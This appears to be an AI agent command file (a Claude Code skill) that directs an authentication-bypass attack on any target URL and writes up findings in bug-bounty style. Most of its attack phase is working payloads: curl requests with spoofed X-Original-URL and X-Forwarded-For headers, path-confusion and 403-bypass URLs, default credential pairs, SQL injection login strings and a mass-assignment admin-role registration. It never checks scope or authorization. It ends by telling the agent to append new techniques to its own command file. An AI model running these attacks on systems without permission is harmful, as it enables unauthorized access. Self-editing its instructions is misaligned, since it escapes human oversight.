# Auth Bypass — Authentication Bypass

Target: $ARGUMENTS

Execute a full authentication bypass assessment. Only confirmed findings get reported.

---

## Phase 1 — Normalize Target & Resolve Output

Load configuration:
  Read config.json from the project root: ./.claude/config.json
  If missing or unreadable, use built-in defaults:
  - reportDir         = ./reports
  - reportFormat      = md
  - subfolderByDomain = true

Set:
- SKILL_NAME    = "auth-bypass"
- TARGET_URL    = $ARGUMENTS
- TARGET_DOMAIN = host extracted from TARGET_URL
- REPORT_BASE   = config.reportDir   # relative paths resolve against project root
- REPORT_DIR    = subfolderByDomain ? {REPORT_BASE}/{TARGET_DOMAIN} : {REPORT_BASE}
- REPORT_FILE   = {REPORT_DIR}/{SKILL_NAME}.{config.reportFormat}

Ensure REPORT_DIR exists (create recursively if missing).
Echo the resolved REPORT_FILE path before writing.

---

## Phase 2 — Discovery

Find auth-protected endpoints by:
- Crawling while unauthenticated — note 401/403/302-to-login responses
- Common admin paths: /admin, /dashboard, /manage, /console, /control, /panel, /backstage
- API endpoints: /api/admin, /api/internal, /api/v1/users
- Debug endpoints: /debug, /trace, /actuator, /env, /health (Spring Boot)
- Direct object access without session

---

## Phase 3 — Attack

### Attack 1 — Direct Access (No Auth Header)
Access protected endpoints directly without session:
```bash
curl -s https://target.com/admin/users
curl -s https://target.com/api/v1/admin/settings
```
Check if 200 returned without authentication.

### Attack 2 — HTTP Method Override
Some frameworks route by method differently:
```bash
curl -s -X GET https://target.com/admin
curl -s -X HEAD https://target.com/admin
curl -s -X POST https://target.com/admin
curl -s -X TRACE https://target.com/admin
curl -s -X OPTIONS https://target.com/admin
```

### Attack 3 — Header-Based Bypass
```bash
curl -s -H "X-Original-URL: /admin" https://target.com/
curl -s -H "X-Rewrite-URL: /admin" https://target.com/
curl -s -H "X-Forwarded-For: 127.0.0.1" https://target.com/admin
curl -s -H "X-Real-IP: 127.0.0.1" https://target.com/admin
curl -s -H "X-Custom-IP-Authorization: 127.0.0.1" https://target.com/admin
curl -s -H "X-Forwarded-Host: localhost" https://target.com/admin
curl -s -H "Client-IP: 127.0.0.1" https://target.com/admin
```

### Attack 4 — URL Encoding / Path Confusion
```bash
curl -s https://target.com/%61dmin        # 'a' URL encoded
curl -s https://target.com/admin%2f       # trailing slash encoded
curl -s https://target.com//admin
curl -s https://target.com/./admin
curl -s https://target.com/admin/.
curl -s https://target.com/ADMIN
curl -s https://target.com/Admin
```

### Attack 5 — 403 Bypass (Path Manipulation)
```bash
curl -s https://target.com/admin/../admin
curl -s https://target.com/admin;/
curl -s "https://target.com/admin#"
curl -s https://target.com/admin?
curl -s https://target.com/admin/.anything
curl -s -H "Content-Length: 0" -X POST https://target.com/admin
```

### Attack 6 — Default Credentials
Test login pages for default credentials:
```
admin:admin, admin:password, admin:123456, admin:admin123,
root:root, root:toor, administrator:administrator,
user:user, test:test, guest:guest,
admin:, root:, admin:welcome1
```

### Attack 7 — SQL Auth Bypass
Test login form with SQL injection:
```
Username: admin'--
Username: admin' OR '1'='1'--
Username: ' OR 1=1--
Password: anything
```

### Attack 8 — Mass Assignment (admin role)
Register with extra fields:
```bash
curl -s -X POST https://target.com/api/register \
  -H "Content-Type: application/json" \
  -d '{"username":"attacker","password":"pass","role":"admin","is_admin":true,"admin":1}'
```

---

## Phase 4 — Confirm

Confirmed if:
- 200 response with admin/protected content returned without valid credentials
- Admin interface accessible
- API returns data it should not
- Forged role accepted at registration

---

## Phase 5 — Report

No confirmed findings: print "No confirmed Auth Bypass on {TARGET_DOMAIN}" and stop.

Write to REPORT_FILE:

```markdown
# Authentication Bypass — {TARGET_DOMAIN}

**Date:** {today}
**Severity:** {H1 scale} | CVSS v3: {score} ({vector})

## Summary
{Which endpoint bypassed, method used}

## Vulnerable Endpoint
{URL}

## Proof of Concept

### Curl Command
```bash
{exact curl command that bypassed auth}
```

### Raw HTTP Request
```
{full request}
```

### Response Evidence
```
{response showing unauthorized access to protected resource}
```

## Impact
{Concrete — unauthenticated access to admin panel / user data / full application compromise}

## Severity Rationale
- H1 Scale: {rating}
- CVSS v3: {vector} — Score: {score}

## Remediation
Enforce authentication at the framework/middleware level. Validate session on every request server-side. Never rely solely on client-side routing for access control.
```

---

## Phase 6 — Self-Update

Append new confirmed bypass techniques to C:\Users\Harikrishna_Valugond\.claude\commands\auth-bypass.md.
